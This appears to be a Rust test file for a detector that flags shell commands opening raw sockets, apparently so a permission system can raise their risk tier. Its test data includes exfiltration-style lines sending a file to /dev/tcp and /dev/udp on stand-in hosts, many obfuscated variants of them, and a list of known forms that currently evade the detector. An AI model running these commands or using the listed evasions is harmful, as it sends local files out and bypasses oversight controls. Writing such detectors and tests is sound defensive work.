use super::*;

/// Every redirect operator, quoting and expansion form §4.7 names.
#[test]
fn socket_lines_match() {
    for cmd in [
        "cat f > /dev/tcp/1.2.3.4/80",
        "cat f > /dev/udp/1.2.3.4/53",
        "exec 3<>/dev/tcp/h/80",
        "cat f &>/dev/tcp/h/80",
        "cat f 2>/dev/tcp/h/80",
        "cat f >>/dev/tcp/h/80",
        "cat f >| /dev/tcp/h/80",
        "bash -c 'cat f > /dev/tcp/h/80'",
        "eval 'cat f > /dev/tcp/h/80'",
        r#"cat f > "/dev/tcp/h/80""#,
        r#"cat f > /dev/"tcp"/h/80"#,
        r#"cat f > /dev/\tcp/h/80"#,
        "cat f > /DEV/TCP/h/80",
        "p=tcp; cat f > /dev/$p/h/80",
        "cat f > /de${v}/tcp/h/80",
        "d=dev/tcp/h/80; cat f > /$d",
        "cat f > /dev/t*/h/80",
        "cat f > /dev/{tcp,udp}/h/80",
        "cat <<EOF\nexec 3<>/dev/tcp/h/80\nEOF",
        // Not a redirect. One ask, never a lower tier (§4.7).
        "grep -c /dev/tcp/ notes.md",
    ] {
        assert!(opens_raw_socket(cmd), "missed: {cmd}");
    }
}

/// Ordinary redirects keep their tier: the floor must not make
/// `cmd > $TMPDIR/out` ask.
#[test]
fn ordinary_lines_do_not_match() {
    for cmd in [
        "cat f > out.txt",
        "python3 x.py > $TMPDIR/out",
        "cmd > $x",
        "cmd 2>/dev/null",
        "cmd > /dev/stderr",
        "cmd > /tmp/$x",
        "cmd 2>&1",
        "diff <(a) <(b)",
        "cat <<EOF\nhi\nEOF",
        "ls /dev/",
    ] {
        assert!(!opens_raw_socket(cmd), "matched: {cmd}");
    }
}

/// The gaps the module doc names. If one of these starts matching, update
/// the doc in the same commit.
#[test]
fn the_documented_gaps_are_still_gaps() {
    for cmd in [
        r"cat f > $'\x2fdev/tcp/h/80'",
        "x=/dev; cat f > $x/tcp/h/80",
        "python3 -c 'import socket; socket.create_connection((\"h\", 80))'",
    ] {
        assert!(!opens_raw_socket(cmd), "now matched, update the doc: {cmd}");
    }
}
